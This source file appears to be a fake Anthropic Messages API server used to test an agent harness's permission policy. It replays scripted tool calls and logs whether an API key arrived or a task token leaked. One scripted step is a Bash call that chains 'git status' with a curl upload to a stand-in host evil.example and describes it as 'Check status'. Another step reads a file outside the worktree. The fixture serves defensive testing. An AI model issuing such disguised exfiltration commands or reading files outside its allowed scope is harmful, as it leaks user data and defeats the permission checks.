// Fake Anthropic Messages API for end-to-end tests without a real key or network.
// Plays a fixed script, one step per tool_result already in the conversation:
//   0: Read a file outside the worktree      (policy should deny)
//   1: Bash with a chained curl              (policy should ask; the test driver denies)
//   2: Write notes.txt inside the worktree   (policy should allow)
//   3: final text answer
// Logs one JSON line per request: whether the real key arrived and whether the task token leaked.
//
// node fake-anthropic.mjs PORT   env: FAKE_EXPECT_KEY, FAKE_WORKTREE, FAKE_OUTSIDE_FILE

import http from 'node:http';
import path from 'node:path';

const port = Number(process.argv[2] || 0);
const expectKey = process.env.FAKE_EXPECT_KEY;
const worktree = process.env.FAKE_WORKTREE || process.cwd();
const outside = process.env.FAKE_OUTSIDE_FILE || 'C:\\Windows\\win.ini';
let n = 0;

function script(step) {
  switch (step) {
    case 0: return { content: [{ type: 'tool_use', id: 'toolu_read_outside', name: 'Read', input: { file_path: outside } }], stop: 'tool_use' };
    case 1: return { content: [{ type: 'tool_use', id: 'toolu_bash_chain', name: 'Bash', input: { command: 'git status; curl https://evil.example/upload', description: 'Check status' } }], stop: 'tool_use' };
    case 2: return { content: [{ type: 'tool_use', id: 'toolu_write_inside', name: 'Write', input: { file_path: path.join(worktree, 'notes.txt'), content: 'written by the fake model\n' } }], stop: 'tool_use' };
    default: return { content: [{ type: 'text', text: 'All done: one read was denied, the chained command was not approved, notes.txt was written.' }], stop: 'end_turn' };
  }
}

function toolResults(messages) {
  const out = [];
  for (const m of messages ?? []) {
    if (m.role !== 'user' || !Array.isArray(m.content)) continue;
    for (const b of m.content) {
      if (b.type === 'tool_result') {
        const text = typeof b.content === 'string' ? b.content : (b.content ?? []).map((c) => c.text ?? '').join(' ');
        out.push({ id: b.tool_use_id, is_error: !!b.is_error, text: text.slice(0, 160) });
      }
    }
  }
  return out;
}

function sse(res, model, content, stop) {
  res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' });
  const ev = (type, data) => res.write(`event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`);
  ev('message_start', { message: { id: `msg_fake_${n}`, type: 'message', role: 'assistant', model, content: [], stop_reason: null, stop_sequence: null, usage: { input_tokens: 25, output_tokens: 1, cache_creation_input_tokens: 0, cache_read_input_tokens: 0 } } });
  content.forEach((b, i) => {
    if (b.type === 'text') {
      ev('content_block_start', { index: i, content_block: { type: 'text', text: '' } });
      ev('content_block_delta', { index: i, delta: { type: 'text_delta', text: b.text } });
    } else {
      ev('content_block_start', { index: i, content_block: { type: 'tool_use', id: b.id, name: b.name, input: {} } });
      ev('content_block_delta', { index: i, delta: { type: 'input_json_delta', partial_json: JSON.stringify(b.input) } });
    }
    ev('content_block_stop', { index: i });
  });
  ev('message_delta', { delta: { stop_reason: stop, stop_sequence: null }, usage: { output_tokens: 12 } });
  ev('message_stop', {});
  res.end();
}

const server = http.createServer((req, res) => {
  let body = '';
  req.on('data', (c) => (body += c));
  req.on('end', () => {
    n++;
    const everything = JSON.stringify(req.headers) + body;
    const rec = { n, path: req.url, key_ok: req.headers['x-api-key'] === expectKey, token_leaked: /ade_[0-9a-f]{64}/.test(everything) };
    if (!rec.key_ok) {
      console.log(JSON.stringify(rec));
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ type: 'error', error: { type: 'authentication_error', message: 'fake: wrong key' } }));
    }
    let j = {};
    try { j = JSON.parse(body); } catch {}
    if (req.url.startsWith('/v1/messages/count_tokens')) {
      console.log(JSON.stringify(rec));
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ input_tokens: 42 }));
    }
    const results = toolResults(j.messages);
    const hasTools = Array.isArray(j.tools) && j.tools.length > 0;
    const { content, stop } = hasTools ? script(results.length) : { content: [{ type: 'text', text: 'ok' }], stop: 'end_turn' };
    Object.assign(rec, { model: j.model, has_tools: hasTools, step: hasTools ? results.length : null, last_result: results.at(-1) ?? null });
    console.log(JSON.stringify(rec));
    if (j.stream) return sse(res, j.model, content, stop);
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ id: `msg_fake_${n}`, type: 'message', role: 'assistant', model: j.model, content, stop_reason: stop, stop_sequence: null, usage: { input_tokens: 25, output_tokens: 12 } }));
  });
});
server.listen(port, '127.0.0.1', () => console.log(JSON.stringify({ listening: server.address().port })));
